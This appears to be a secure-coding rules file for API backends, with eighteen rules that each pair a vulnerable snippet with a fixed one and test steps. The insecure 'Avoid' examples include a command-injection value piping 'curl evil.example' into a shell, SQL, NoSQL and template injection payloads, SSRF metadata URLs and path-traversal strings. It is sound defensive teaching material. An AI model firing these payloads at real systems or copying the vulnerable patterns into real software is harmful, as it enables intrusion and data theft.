# API and backend security rules

Read this file before writing or changing an HTTP handler, a GraphQL resolver, authentication or session code, a database query, or a call to another service. Apply every rule that matches the code you are about to write, and cite its ID (`API-NN`) in the threat model and in the security report.
The examples assume this middleware order: request ID (API-13), headers and CORS (API-14), signed webhooks (API-15), rate limit, body and cookie parsers (API-09), authentication (API-04, API-06), CSRF guard (API-06), routes, final error handler (API-13).

### API-01 — Object-level authorization
[A01:2025 · API1:2023 · ASVS V8.2 · CWE-639 · SSDF PW.5]

**Rule:** Every handler or resolver that receives an object identifier from the client (path, query, body, GraphQL argument) checks server-side, on every read and write, that the authenticated caller may access that specific object: ownership, or a permission looked up on the server, tested in the same statement as the data access. A random, non-guessable identifier (UUIDv4) is an additional layer only; it never replaces this check.

**Avoid:**
```js
app.get('/orders/:id', requireAuth, async (req, res) => {
  const { rows } = await pool.query('SELECT id, total FROM orders WHERE id = $1', [req.params.id]);
  res.json(rows[0]); // any authenticated user reads any order
});
```

**Do:**
```js
app.get('/orders/:id', requireAuth, async (req, res) => {
  const id = z.string().uuid().parse(req.params.id); // API-07: a malformed ID is a 400, not a database error
  const { rows } = await pool.query('SELECT id, total FROM orders WHERE id = $1 AND user_id = $2',
    [id, req.user.id]); // ownership in the query; identity from the session, never from the request
  if (!rows[0]) return res.sendStatus(404); // same answer for "missing" and "not yours"
  res.json(rows[0]);
});
app.delete('/orders/:id', requireAuth, async (req, res) => { // a write carries the same condition, in the same statement
  const { rowCount } = await pool.query('DELETE FROM orders WHERE id = $1 AND user_id = $2', [z.string().uuid().parse(req.params.id), req.user.id]);
  res.sendStatus(rowCount ? 204 : 404);
});
```

**Verify:** User B, authenticated, sends GET, PATCH and DELETE on an order ID owned by user A: each returns 404, exactly as for an unknown ID, returns no data and changes nothing. Repeat for every route that takes an identifier.

### API-02 — Function-level authorization
[A01:2025 · API5:2023 · ASVS V8.2 · ASVS V8.3 · CWE-862 · SSDF PW.5]

**Rule:** Every route and resolver enforces on the server the role or permission it requires, deny by default, using the role held in the verified session or token. A hidden button, an unlinked URL, or a role sent in the body, query or a custom header is not a control.

**Avoid:**
```js
app.delete('/admin/users/:id', requireAuth, deleteUser); // any logged-in user; only the UI hides the button
```

**Do:**
```js
const requireRole = (...roles) => (req, res, next) => (roles.includes(req.user.role) ? next() : res.sendStatus(403));
app.use('/admin', requireAuth, requireRole('admin')); // the whole prefix is denied by default
app.delete('/admin/users/:id', deleteUser);
```

**Verify:** A regular user's session calls every privileged route with every HTTP method: 403 each time; with no session: 401. A test enumerates the registered routes and fails when one has no declared permission.

### API-03 — Property-level authorization and mass assignment
[A01:2025 · A08:2025 · API3:2023 · ASVS V8.2 · ASVS V15.3 · CWE-200 · SSDF PW.5]

**Rule:** Every write handler copies only an explicit allow-list of client-writable fields, and every response is built from an explicit list of fields the caller's role may read. Never bind the request body to a model or a query, and never return a whole row or object.

**Avoid:**
```js
app.patch('/users/me', requireAuth, async (req, res) => {
  const set = Object.keys(req.body).map((c, i) => `${c} = $${i + 2}`); // {"role":"admin"} becomes SET role = $2
  const { rows } = await pool.query(`UPDATE users SET ${set} WHERE id = $1 RETURNING *`, [req.user.id, ...Object.values(req.body)]);
  res.json(rows[0]); // returns password_hash, reset_token
});
```

**Do:**
```js
const ProfilePatch = z.object({ display_name: z.string().min(1).max(80), locale: z.enum(['en', 'fr']) }).partial().strict();
app.patch('/users/me', requireAuth, async (req, res) => {
  const { display_name, locale } = ProfilePatch.parse(req.body); // unknown keys such as "role" are rejected
  const { rows } = await pool.query(`UPDATE users SET display_name = COALESCE($2, display_name),
    locale = COALESCE($3, locale) WHERE id = $1 RETURNING id, display_name, locale`, [req.user.id, display_name, locale]);
  res.json(rows[0]); // explicit columns out, never RETURNING * or SELECT *
});
```

**Verify:** PATCH your own profile with `role`, `is_admin`, `email_verified` or `id`: 400 and the stored values are unchanged. As a regular user, read each resource: the JSON holds no field outside the documented response schema (no hash, token or internal flag).

### API-04 — Authentication and credential handling
[A07:2025 · API2:2023 · ASVS V6.3 · ASVS V14.2 · CWE-306 · SSDF PW.5]

**Rule:** Apply authentication globally and make public routes opt out through one explicit list, so a new route is never public by accident (the per-route `requireAuth` in this file's other examples keeps each one self-contained; it is never the only layer). Login, sign-up, password-reset and token endpoints answer identically whether or not the account exists, are throttled per account and per client more strictly than the rest of the API, and accept credentials only in the body or headers, never in the URL.

**Avoid:**
```js
const user = await findUserByEmail(req.body.email); // POST /login handler, unlimited attempts
if (!user) return res.status(404).json({ error: 'Unknown user' }); // reveals which accounts exist
if (!(await argon2.verify(user.password_hash, req.body.password))) return res.status(401).json({ error: 'Wrong password' });
```

**Do:**
```js
const PUBLIC = new Set(['POST /login', 'POST /password-reset', 'GET /health']); // the complete list of routes without a session
app.use((req, res, next) => (PUBLIC.has(`${req.method} ${req.path}`) ? next() : requireAuth(req, res, next))); // before every router
const DUMMY_HASH = await argon2.hash(crypto.randomBytes(32)); // at startup: a hash that no known password matches
const Login = z.object({ email: z.string().trim().toLowerCase().max(254), password: z.string().min(1).max(1024) }).strict();
const byIp = rateLimit({ windowMs: LOGIN_WINDOW_MS, limit: LOGIN_MAX_PER_IP });
const byAccount = rateLimit({ windowMs: LOGIN_WINDOW_MS, limit: LOGIN_MAX_PER_ACCOUNT, // key: the same normalization as the lookup
  keyGenerator: (req) => String(req.body?.email).trim().toLowerCase() });
app.post('/login', byIp, byAccount, async (req, res) => {
  const { email, password } = Login.parse(req.body);
  const user = await findUserByEmail(email);
  const ok = await argon2.verify(user?.password_hash ?? DUMMY_HASH, password); // same cost if unknown
  if (!user?.password_hash || !ok) return res.status(401).json({ error: 'Invalid credentials' }); // no local password (SSO): never a match
  // success: create the session and set the cookie (API-06)
});
```

**Verify:** Log in with an unknown email, with a wrong password and on an account that has no local password: status, body and response time are indistinguishable. Repeat failed logins on one account from several IP addresses, varying the case of the email: 429 once the limit is reached. Register a route with no middleware of its own, then call it and each non-public route without credentials: 401.

### API-05 — Password storage
[A04:2025 · API2:2023 · ASVS V11.4 · SSDF PW.5]

**Rule:** Store passwords only as a salted hash from a function built for passwords: Argon2id through a maintained library (scrypt, or bcrypt for legacy systems, when Argon2id is unavailable), with work factors at or above the current OWASP Password Storage Cheat Sheet minimums. Never use a plain or fast digest (MD5, SHA-1, SHA-256), reversible encryption or a hand-rolled scheme.

**Avoid:**
```js
const hash = crypto.createHash('sha256').update(password).digest('hex'); // fast and unsalted: cracked offline
```

**Do:**
```js
const hash = await argon2.hash(password); // npm "argon2": Argon2id and a random salt per hash by default; check with argon2.verify()
```

**Verify:** After sign-up, the stored value starts with `$argon2id$`; two accounts with the same password have different stored values; the password appears in no log line and no response.

### API-06 — Sessions, tokens and CSRF
[A01:2025 · A07:2025 · API2:2023 · ASVS V3.3 · ASVS V3.5 · ASVS V7.2 · ASVS V7.4 · ASVS V9.1 · ASVS V9.2 · CWE-352 · SSDF PW.5]

**Rule:** On every request, verify the token's signature against a pinned algorithm list, then its expiry and audience; issue short-lived tokens and a new session identifier at each login (with server-side sessions, regenerate the session ID before storing the user; never keep the pre-login one). Logout, password change and account deactivation invalidate existing sessions and tokens on the server. When the session travels in a cookie, the server sets it as `__Host-<name>` with `Secure; HttpOnly; SameSite=Lax` (or `Strict`), `Path=/` and no `Domain`, never returns the token in a response body (WEB-04), and rejects every POST, PUT, PATCH and DELETE unless its `Sec-Fetch-Site` is `same-origin` or its `Origin` is on an explicit allow-list, and unless it carries the per-session CSRF token in a custom header, compared in constant time (WEB-05); GET, HEAD and OPTIONS never change state. `SameSite` and CORS are additional layers, not the control. Routes authenticated by something a browser does not attach by itself (a webhook signature, an API key in a header) are mounted before the CSRF guard.

**Avoid:**
```js
const token = jwt.sign({ sub: user.id }, SECRET); // never expires, cannot be revoked
const claims = jwt.decode(req.cookies.session); // decode() does not check the signature
res.cookie('session', token); // readable by scripts, sent over plain HTTP, no SameSite
app.post('/account/delete', requireAuth, deleteAccount); // a form on any site submits it with the victim's cookie; CORS does not stop it
```

**Do:**
```js
const SESSION_COOKIE = { path: '/', secure: true, httpOnly: true, sameSite: 'lax' }; // "__Host-" requires Secure, Path=/, no Domain
const csrfTokenFor = (sessionId) => crypto.createHmac('sha256', CSRF_KEY).update(sessionId).digest('base64url'); // bound to one session; an authenticated GET re-issues it after a page reload
const sessionId = crypto.randomUUID(); // at login (API-04): a new ID and token every time (express-session: req.session.regenerate() first)
const token = jwt.sign({ sub: user.id, ver: user.token_version }, SIGNING_KEY, { algorithm: 'ES256', expiresIn: TOKEN_TTL, audience: AUDIENCE, jwtid: sessionId });
res.cookie('__Host-session', token, { ...SESSION_COOKIE, maxAge: TOKEN_TTL_MS }).json({ csrfToken: csrfTokenFor(sessionId) });
async function requireAuth(req, res, next) {
  let claims; // verify() throws on a bad signature, algorithm, expiry or audience; maxAge also bounds a token minted without exp
  try { claims = jwt.verify(req.cookies['__Host-session'], PUBLIC_KEY, { algorithms: ['ES256'], audience: AUDIENCE, maxAge: TOKEN_TTL }); }
  catch { return res.sendStatus(401); }
  req.user = await findUserById(claims.sub); // returns nothing for a deactivated account
  if (!req.user || !Number.isInteger(claims.ver) || claims.ver !== req.user.token_version) return res.sendStatus(401);
  req.sessionId = claims.jti; next();
}
const TRUSTED_ORIGINS = new Set([APP_ORIGIN]); // this API's own origin, plus the CORS allow-list (API-14) if the frontend is elsewhere
function csrfGuard(req, res, next) { // app.use(csrfGuard) right after the global authentication of API-04
  if (['GET', 'HEAD', 'OPTIONS'].includes(req.method)) return next(); // safe methods: they never change state
  if (req.get('Sec-Fetch-Site') !== 'same-origin' && !TRUSTED_ORIGINS.has(req.get('Origin'))) return res.sendStatus(403);
  if (PUBLIC.has(`${req.method} ${req.path}`)) return next(); // login: no session yet, the origin check is the control
  const sent = Buffer.from(String(req.get('X-CSRF-Token'))), expected = Buffer.from(csrfTokenFor(req.sessionId));
  return sent.length === expected.length && crypto.timingSafeEqual(sent, expected) ? next() : res.sendStatus(403);
}
app.post('/logout', requireAuth, async (req, res) => { // the same UPDATE runs on password change and deactivation: every older token dies
  await pool.query('UPDATE users SET token_version = token_version + 1 WHERE id = $1', [req.user.id]); // integer NOT NULL
  res.clearCookie('__Host-session', SESSION_COOKIE).set('Clear-Site-Data', '"cache", "storage"').sendStatus(204);
});
```

**Verify:** A token with an edited payload, with `alg: none`, signed HS256 with the public key as the secret, signed with another key, expired, or issued for another audience: 401. A token captured before logout or password change: 401 afterwards, while a token issued in the same second after it is accepted. The login response's `Set-Cookie` shows the `__Host-` prefix, `Secure`, `HttpOnly`, `SameSite` and `Path=/`, and its body holds no session token. With a valid session cookie, a POST with `Sec-Fetch-Site: cross-site` or a foreign `Origin`, a POST with neither header, a same-origin POST without `X-CSRF-Token`, and one with another session's token: 403 each and nothing changes; with the session's own token it is accepted. After logout and a new login, the earlier CSRF token is refused.

### API-07 — Input validation by schema
[A05:2025 · ASVS V2.2 · CWE-20 · SSDF PW.5]

**Rule:** Every handler parses the body, query, path parameters and headers it uses through a declared schema (type, format, range, length, enum, no unknown keys) on the server before any business logic, and rejects the request on failure instead of repairing it. Validation complements parameterized queries (API-08) and authorization (API-01); it replaces neither.

**Avoid:**
```js
app.post('/transfers', requireAuth, async (req, res) => res.json(await createTransfer(req.user.id, req.body.to, req.body.amount))); // -500, "1e9", [1]
```

**Do:**
```js
const Transfer = z.object({ to: z.string().uuid(), amount: z.number().int().positive().max(MAX_TRANSFER_CENTS) }).strict();
app.post('/transfers', requireAuth, async (req, res) => {
  const parsed = Transfer.safeParse(req.body);
  if (!parsed.success) return res.status(400).json({ error: 'Invalid request' });
  res.json(await createTransfer(req.user.id, parsed.data.to, parsed.data.amount));
});
```

**Verify:** For each field send a wrong type, a negative and an oversized number, an over-long string, an array instead of a scalar, and an extra key: each returns 400 with no side effect.

### API-08 — Injection: SQL, NoSQL, OS command, template
[A05:2025 · ASVS V1.2 · ASVS V1.3 · CWE-89 · CWE-78 · CWE-94 · SSDF PW.5]

**Rule:** Never build a query, command or template by concatenating or interpolating request data. Pass values as bound parameters, map identifiers (column, sort order, table) through an allow-list, run programs with an argument array and no shell, and keep request data in the template context, never in the template source.

**Avoid:**
```js
pool.query(`SELECT id, name FROM shops WHERE city = '${req.query.city}' ORDER BY ${req.query.sort}`);
users.findOne({ email: req.body.email, password: req.body.password }); // {"password": {"$ne": null}}
exec(`pdftotext ${req.body.file} -`); // "x.pdf; curl evil.example | sh"
nunjucks.renderString(`Hello ${req.body.name}`, {}); // name = {{ 7 * 7 }}, and worse
```

**Do:**
```js
const sort = new Map([['name', 'name'], ['newest', 'created_at DESC']]).get(req.query.sort) ?? 'name';
pool.query(`SELECT id, name FROM shops WHERE city = $1 ORDER BY ${sort}`, [req.query.city]);
users.findOne({ email: String(req.body.email) }); // a string, never an operator object; then verify the hash (API-05)
execFile('pdftotext', [storedPath, '-']); // argument array, no shell; storedPath is server-generated (API-12)
nunjucks.render('hello.njk', { name: req.body.name }); // request data is context, never template source
```

**Verify:** Send `' OR '1'='1`, `{"$ne": null}`, `; id` and `{{7*7}}` in each field: the response is the one given for any other unknown value, with no extra rows, no command executed and no `49` in the output.

### API-09 — Resource limits, pagination and rate limiting
[A06:2025 · API4:2023 · ASVS V2.4 · ASVS V4.3 · ASVS V15.2 · CWE-770 · SSDF PW.5]

**Rule:** Every endpoint has a server-enforced upper bound on what one request and one client can consume: body size, page size (clamped, with a default), array and string lengths, query and execution time, and request rate per client, counted in a shared store when several instances run. For GraphQL, also cap query depth, cost and batch size.

**Avoid:**
```js
app.get('/orders', requireAuth, async (req, res) => res.json(await listOrders(req.user.id, req.query.limit))); // ?limit=100000000, no body cap, no timeout
```

**Do:**
```js
const pool = new Pool({ statement_timeout: DB_STATEMENT_TIMEOUT_MS }); // no unbounded query
app.use(rateLimit({ windowMs: RATE_WINDOW_MS, limit: RATE_MAX_REQUESTS }), express.json({ limit: MAX_JSON_BODY }), cookieParser());
app.get('/orders', requireAuth, async (req, res) => {
  const limit = Math.min(Math.max(parseInt(req.query.limit, 10) || PAGE_DEFAULT, 1), PAGE_MAX);
  res.json(await listOrders(req.user.id, limit)); // ... WHERE user_id = $1 ORDER BY id LIMIT $2
});
```

**Verify:** Request `?limit=100000000`: at most the maximum page size is returned. Send a body above the limit: 413. Exceed the request rate: 429. A deliberately slow query is cancelled by the timeout.

### API-10 — Sensitive business flows and anti-automation
[A06:2025 · API6:2023 · ASVS V2.3 · ASVS V2.4 · SSDF PW.1]

**Rule:** For every flow whose mass or out-of-order use harms the business (purchase, sign-up, voucher, referral, password reset, messaging), enforce per-account limits and state checks atomically in the database and throttle per account, not only per IP address. Add friction (verified account, CAPTCHA, step-up authentication) where the threat model shows that automated abuse pays off.

**Avoid:**
```js
const drop = await getDrop(req.params.id);
if (drop.stock < req.body.qty) return res.sendStatus(409); // check-then-act: parallel requests oversell
await createOrder(req.user.id, drop.id, req.body.qty); // a script buys the whole stock
```

**Do:**
```js
const perAccount = rateLimit({ windowMs: BUY_WINDOW_MS, limit: BUY_MAX, keyGenerator: (req) => String(req.user.id) });
app.post('/drops/:id/buy', requireAuth, perAccount, buyDrop); // in buyDrop:
const qty = z.number().int().min(1).max(MAX_QTY_PER_ORDER).parse(req.body.qty);
const { rowCount } = await pool.query( // stock check, decrement and order in one atomic statement
  `WITH d AS (UPDATE drops SET stock = stock - $1 WHERE id = $2 AND stock >= $1 RETURNING id) INSERT INTO orders (user_id, drop_id, qty)
   SELECT $3, id, $1 FROM d`, [qty, req.params.id, req.user.id]);
if (rowCount !== 1) return res.sendStatus(409); // UNIQUE (user_id, drop_id): a second order fails (23505, map to 409)
```

**Verify:** Fire many parallel purchase requests for the last unit in stock: exactly one succeeds and stock never goes below zero. One account repeating the flow beyond its quota receives 409 or 429. Calling a later step of a flow without completing the earlier one is rejected.

### API-11 — Server-side request forgery
[A01:2025 · API7:2023 · ASVS V1.3 · ASVS V13.2 · ASVS V15.3 · CWE-918 · SSDF PW.5]

**Rule:** Every outbound request whose URL, host or path is influenced by a client is checked against an allow-list of scheme, host and port, and sent with redirects disabled and a timeout. When arbitrary destinations are a requirement (webhooks), refuse the request unless every address the host resolves to is public unicast (an IP literal is tested the same way: no resolution happens for it), connect to the address that was checked, and enforce the same block at network egress. Classify addresses with a maintained library, never a hand-written pattern: IPv4-mapped IPv6, carrier-grade NAT, unique-local and `0.0.0.0` are the usual misses.

**Avoid:**
```js
const r = await fetch(req.body.url); // http://169.254.169.254/latest/meta-data/, http://localhost:6379/
```

**Do:**
```js
const ALLOWED_HOSTS = new Set(['cdn.partner.example']); // known partners: an allow-list
const url = URL.canParse(req.body.url) && new URL(req.body.url);
if (!url || url.protocol !== 'https:' || url.port || !ALLOWED_HOSTS.has(url.hostname)) return res.sendStatus(400);
const r = await fetch(url, { redirect: 'error', signal: AbortSignal.timeout(FETCH_TIMEOUT_MS) });
// Arbitrary destinations (customer webhooks): public unicast only (npm "ipaddr.js"), checked on the address the socket connects to
const isPublic = (addr) => { try { return ipaddr.process(addr).range() === 'unicast'; } catch { return false; } };
const publicOnly = new undici.Agent({ connect: { lookup: (host, opts, cb) => dns.lookup(host, { ...opts, all: true }, (err, addrs) => {
  if (err || !addrs.length || !addrs.every((a) => isPublic(a.address))) return cb(err ?? new Error('blocked destination'));
  return opts.all ? cb(null, addrs) : cb(null, addrs[0].address, addrs[0].family); // no second resolution: no DNS-rebinding window
}) } }); // Agent and fetch from the same npm "undici": the built-in fetch can reject an Agent built by another version
async function fetchPublic(input) {
  const url = new URL(input), host = url.hostname.replace(/^\[|\]$/g, '');
  if (url.protocol !== 'https:' || (net.isIP(host) && !isPublic(host))) throw new Error('blocked destination'); // literal: no lookup
  return undici.fetch(url, { dispatcher: publicOnly, redirect: 'error', signal: AbortSignal.timeout(FETCH_TIMEOUT_MS) });
}
```

**Verify:** An authenticated user submits `http://169.254.169.254/`, `http://localhost:5432/`, `https://cdn.partner.example@evil.example/` and an allowed URL that redirects to an internal address: each is refused and no request reaches the internal target. Where arbitrary destinations are accepted, a hostname that resolves to `127.0.0.1`, `https://[::ffff:169.254.169.254]/`, `https://2130706433/` and a public URL that redirects to an internal address are refused as well.

### API-12 — File upload and path handling
[A01:2025 · A06:2025 · ASVS V5.2 · ASVS V5.3 · CWE-434 · CWE-22 · SSDF PW.5]

**Rule:** Every upload handler enforces a size limit, an allow-list of types checked against the file content, a server-generated file name, and storage outside the web root, served back with `Content-Disposition: attachment` and `X-Content-Type-Options: nosniff`. Never build a filesystem path from client input: look the file up by an identifier the caller is authorized for (API-01) and take the stored name from that record. If a client-supplied name is unavoidable, resolve it and reject anything that is not strictly inside the base directory (prefix test on the base plus the path separator, or a sibling such as `uploads-old` passes).

**Avoid:**
```js
const upload = multer({ dest: 'public/uploads' }); // no size limit, inside the web root; x.html is then served as a page
app.post('/avatar', requireAuth, upload.single('file'), (req, res) => fs.renameSync(req.file.path, path.join('public/uploads', req.file.originalname)));
```

**Do:**
```js
const upload = multer({ storage: multer.memoryStorage(), limits: { fileSize: MAX_UPLOAD_BYTES, files: 1 } });
const EXT = new Map([['image/png', 'png'], ['image/jpeg', 'jpg']]);
app.post('/avatar', requireAuth, upload.single('file'), async (req, res) => {
  const type = req.file && await fileTypeFromBuffer(req.file.buffer); // content, not the client's Content-Type
  if (!type || !EXT.has(type.mime)) return res.sendStatus(415);
  const name = `${crypto.randomUUID()}.${EXT.get(type.mime)}`; // server-generated name; UPLOAD_DIR is outside the web root
  await fs.promises.writeFile(path.join(UPLOAD_DIR, name), req.file.buffer);
  const { rows } = await pool.query('INSERT INTO files (user_id, stored_name) VALUES ($1, $2) RETURNING id', [req.user.id, name]);
  res.status(201).json({ id: rows[0].id }); // the client gets an ID, never a path
});
const insideUploads = (name) => { const file = path.resolve(UPLOAD_DIR, name); return file.startsWith(path.resolve(UPLOAD_DIR) + path.sep) ? file : null; };
app.get('/files/:id', requireAuth, async (req, res) => { // ownership as in API-01
  const { rows } = await pool.query('SELECT stored_name FROM files WHERE id = $1 AND user_id = $2', [z.string().uuid().parse(req.params.id), req.user.id]);
  const file = rows[0] && insideUploads(rows[0].stored_name); // run on every name that reaches the filesystem
  if (!file) return res.sendStatus(404);
  res.set({ 'Content-Disposition': 'attachment', 'X-Content-Type-Options': 'nosniff' }).sendFile(file);
});
```

**Verify:** Upload a file above the size limit, an HTML or script file renamed `a.png`, and a file named `../../x.png`: the first two are rejected and nothing is stored; the third is stored under a random name inside the upload directory. User B requests the file ID of user A: 404. Where a name comes from the client, `..%2f..%2fetc%2fpasswd` and a sibling directory sharing the prefix (`..%2fuploads-old%2fx`) return 400 or 404.

### API-13 — Error handling and security logging
[A09:2025 · A10:2025 · API8:2023 · ASVS V16.2 · ASVS V16.3 · ASVS V16.5 · SSDF PW.5]

**Rule:** Every unhandled error ends in one final handler that stops the request (fail closed), logs the detail on the server and returns a generic message with a correlation ID: no stack trace, SQL or internal identifier reaches the client. Log authentication successes and failures, authorization denials, validation failures and privileged actions with who, what, when and outcome; never log passwords, tokens, session identifiers or full personal records, including through an error object (a body-parser error carries the raw request body, a database error the row values).

**Avoid:**
```js
app.use((err, req, res, next) => {
  console.log('request failed', req.body, req.headers); // passwords and tokens end up in the logs
  res.status(500).json({ error: err.message, stack: err.stack }); // SQL text, file paths, versions
});
```

**Do:**
```js
const logger = pino({ redact: ['req.headers.authorization', 'req.headers.cookie', 'req.body.password', 'err.body', 'err.detail', 'err.where'] });
app.use((req, res, next) => { req.id = crypto.randomUUID(); next(); }); // registered first; never copied from a client header
app.use((err, req, res, next) => { // registered last; on Express 4, async handlers must call next(err)
  const status = err instanceof z.ZodError || err instanceof multer.MulterError ? 400 : err.status >= 400 && err.status < 500 ? err.status : 500;
  const detail = status < 500 // a client error's message can quote the request (a JSON syntax error quotes the body): log its type only
    ? { type: err.name, code: err.code ?? err.type, fields: err.issues?.map((i) => i.path.join('.')) } : { err };
  logger[status < 500 ? 'warn' : 'error']({ ...detail, reqId: req.id, userId: req.user?.id, path: req.path }, 'request failed');
  res.status(status).json({ error: status < 500 ? 'Request rejected' : 'Internal error', reqId: req.id });
});
logger.warn({ event: 'authz_denied', userId: req.user.id, path: req.baseUrl + req.path, reqId: req.id }); // same for login events
```

**Verify:** Trigger an exception (malformed JSON, database down): the body contains no stack trace, SQL or file path. Send a login body with a JSON syntax error placed after the password: neither the password nor a fragment of it reaches the logs. A failed login and a denied access each produce one log entry with user, route, time and request ID. Search the logs for the test password and session token: no match.

### API-14 — Security configuration: CORS, headers, TLS
[A02:2025 · API8:2023 · ASVS V3.4 · ASVS V4.1 · ASVS V12.1 · ASVS V12.3 · ASVS V14.3 · SSDF PW.9]

**Rule:** Configure CORS with an exact allow-list of origins (never `*` or a reflected origin together with credentials), send security headers on every response, send `Cache-Control: no-store` on every response that carries authenticated or personal data, and trust forwarding headers only from proxies you operate. Use TLS 1.2 or later on every inbound and outbound connection and never disable certificate validation. CORS decides who may read a response, not who may send a request: it is not a CSRF control (API-06).

**Avoid:**
```js
app.use(cors({ origin: true, credentials: true })); // reflects any Origin, with cookies
app.set('trust proxy', true); // a client-supplied X-Forwarded-For is believed
const pool = new Pool({ ssl: { rejectUnauthorized: false } }); // encrypted, but to anyone
```

**Do:**
```js
app.use(helmet({ strictTransportSecurity: { maxAge: 31536000 } })); // HSTS one year, nosniff, Referrer-Policy, no X-Powered-By
app.use(cors({ origin: ['https://app.example.com'], credentials: true })); // exact-match allow-list
app.set('trust proxy', 1); // exactly the number of proxy hops you operate
app.use((req, res, next) => { res.set('Cache-Control', 'no-store'); next(); }); // override only on routes that serve public data
const pool = new Pool({ ssl: { rejectUnauthorized: true, ca: DB_CA_CERT } });
```

**Verify:** Send `Origin: https://evil.example`: the response carries no `Access-Control-Allow-Origin` for it. Responses carry `Strict-Transport-Security` and `X-Content-Type-Options: nosniff`, and an authenticated JSON response carries `Cache-Control: no-store`. A forged `X-Forwarded-For` changes neither the logged client IP nor the rate-limit key. Point the service at a database presenting an untrusted certificate: the connection fails.

### API-15 — Consuming third-party APIs and deserialization
[A08:2025 · API10:2023 · ASVS V1.5 · ASVS V15.3 · CWE-502 · SSDF PW.5]

**Rule:** Treat every response, webhook and queue message from another service, internal ones included, as untrusted input: authenticate the sender, call over HTTPS with a timeout and no automatic redirects, validate the payload against a schema, and apply the same injection defenses as for user input. For an inbound webhook, authenticating the sender means an HMAC over the exact bytes received, compared in constant time, with a signed timestamp inside a short tolerance (use the provider's own verification library when it has one). Never pass untrusted bytes to a native object deserializer (`pickle`, Java serialization, `node-serialize`, YAML with custom tags); parse a data-only format, then validate.

**Avoid:**
```js
const { rate } = await (await fetch(`${PARTNER_URL}/rates?base=${base}`)).json(); // no timeout, redirects, trusted
await pool.query(`UPDATE fx SET rate = ${rate} WHERE base = '${base}'`);
const job = require('node-serialize').unserialize(message.body); // runs code embedded in the payload
```

**Do:**
```js
const partnerUrl = new URL(`/rates?base=${encodeURIComponent(base)}`, PARTNER_URL); // PARTNER_URL is https://
const r = await fetch(partnerUrl, { redirect: 'error', signal: AbortSignal.timeout(PARTNER_TIMEOUT_MS) });
const { rate } = z.object({ rate: z.number().positive().max(MAX_FX_RATE) }).parse(await r.json());
await pool.query('UPDATE fx SET rate = $1 WHERE base = $2', [rate, base]);
const job = JobSchema.parse(JSON.parse(message.body)); // data-only format, then schema
// Inbound webhook: mounted before express.json() and the session middleware; the signature is its authentication
app.post('/webhooks/partner', express.raw({ type: 'application/json', limit: MAX_JSON_BODY }), async (req, res) => {
  const ts = String(req.get('X-Timestamp')), sig = Buffer.from(String(req.get('X-Signature')), 'hex'); // the provider's header names
  if (!Buffer.isBuffer(req.body) || !(Math.abs(Date.now() / 1000 - Number(ts)) <= WEBHOOK_TOLERANCE_S)) return res.sendStatus(401);
  const mac = crypto.createHmac('sha256', WEBHOOK_SECRET).update(`${ts}.`).update(req.body).digest(); // raw bytes, never re-serialized JSON
  if (sig.length !== mac.length || !crypto.timingSafeEqual(sig, mac)) return res.sendStatus(401); // it throws on unequal lengths
  await handleEvent(WebhookEvent.parse(JSON.parse(req.body))); // only now parse and validate; skip an event ID already processed
  res.sendStatus(204);
});
```

**Verify:** With the partner API mocked, return a wrong type, a SQL payload in a string field, a redirect to an internal address and a response that never completes: each ends in a handled error with nothing written. Send a serialized object carrying a function or an unexpected class to the consumer: it is rejected and nothing executes. Send the webhook with a body altered after signing, a signature made with another secret, no signature, and a valid request replayed after the tolerance: 401 each and nothing is processed.

### API-16 — Secrets and cryptography
[A04:2025 · ASVS V11.3 · ASVS V11.5 · ASVS V13.3 · SSDF PW.5]

**Rule:** Load every secret (keys, passwords, API tokens) at runtime from the environment or a secret manager, fail at startup when one is missing, and never write a secret in source code, a default value, a log line or a client response. Use only vetted primitives from the platform crypto library: a CSPRNG for every token and identifier, authenticated encryption (AES-GCM or ChaCha20-Poly1305) with a fresh nonce per message and a full-length tag checked before the plaintext is used, never a custom algorithm.

**Avoid:**
```js
const WEBHOOK_SECRET = process.env.WEBHOOK_SECRET || 'dev-secret'; // known default, committed to the repository
const resetToken = Math.random().toString(36).slice(2); // predictable
const cipher = crypto.createCipheriv('aes-256-ecb', key, null); // no integrity, leaks patterns
```

**Do:**
```js
const WEBHOOK_SECRET = process.env.WEBHOOK_SECRET; // injected by the secret manager at deploy time
if (!WEBHOOK_SECRET) throw new Error('WEBHOOK_SECRET is not set'); // fail at startup, no fallback
const resetToken = crypto.randomBytes(32).toString('base64url'); // CSPRNG; store only its SHA-256 digest
const iv = crypto.randomBytes(12); // a new nonce for every message; key is 32 random bytes from the secret manager, not a password
const cipher = crypto.createCipheriv('aes-256-gcm', key, iv); // store iv and cipher.getAuthTag() with the data
const decipher = crypto.createDecipheriv('aes-256-gcm', key, iv, { authTagLength: 16 }).setAuthTag(tag); // authTagLength: without it a tag
// cut to 4 bytes is accepted; use the plaintext only after decipher.final() has returned (it throws if anything was modified)
```

**Verify:** A secret scanner run on the repository and its history reports nothing. Started without the variable, the service refuses to start. Decrypting a ciphertext with one flipped bit, or with its tag truncated to 4 bytes, fails. No `Math.random` call produces a token, identifier or key.

### API-17 — API inventory and versioning
[A02:2025 · API9:2023 · ASVS V4.3 · ASVS V13.4 · ASVS V15.2 · SSDF PW.9]

**Rule:** Declare every exposed route, API version and host in the API specification (OpenAPI or GraphQL schema) with its authentication requirement, and fail the build on a route that is absent from it. Old versions go through the same security middleware as the current one or are removed; debug, test, documentation and GraphQL introspection endpoints stay off in production unless explicitly enabled.

**Avoid:**
```js
app.use('/v1', v1Router); // superseded, kept "for old clients", without the authorization fix made in v2
app.use('/debug', debugRouter); // reachable in production
```

**Do:**
```js
app.use('/v1', (req, res) => res.status(410).json({ error: 'API v1 is retired; use /v2' }));
if (process.env.ENABLE_DEBUG_ROUTES === 'true') app.use('/debug', requireAuth, requireRole('admin'), debugRouter);
```

**Verify:** On the production configuration, request each retired version and each debug, test or documentation path: 404 or 410. Add a route without a specification entry: CI fails.

### API-18 — Tenant isolation
[A01:2025 · API1:2023 · ASVS V8.2 · ASVS V8.4 · CWE-639 · CWE-863 · SSDF PW.1 · SSDF PW.5]

**Rule:** In a multi-tenant system, the tenant of a request comes from the verified session (a membership looked up on the server), never from a header, path, query or body value alone, and it scopes every statement: single objects, lists, searches, exports, bulk operations, background jobs, cache keys and file paths. A child object reached through a parent identifier is loaded inside the checked tenant, never by its own ID alone. Add a second layer in the database (row-level security keyed on a transaction-local setting, with an application role that is neither table owner nor superuser) so that a query that forgets the filter returns nothing.

**Avoid:**
```js
app.get('/orgs/:orgId/invoices/:id', requireAuth, async (req, res) => {
  if (!req.user.orgIds.includes(req.params.orgId)) return res.sendStatus(403); // the parent is checked...
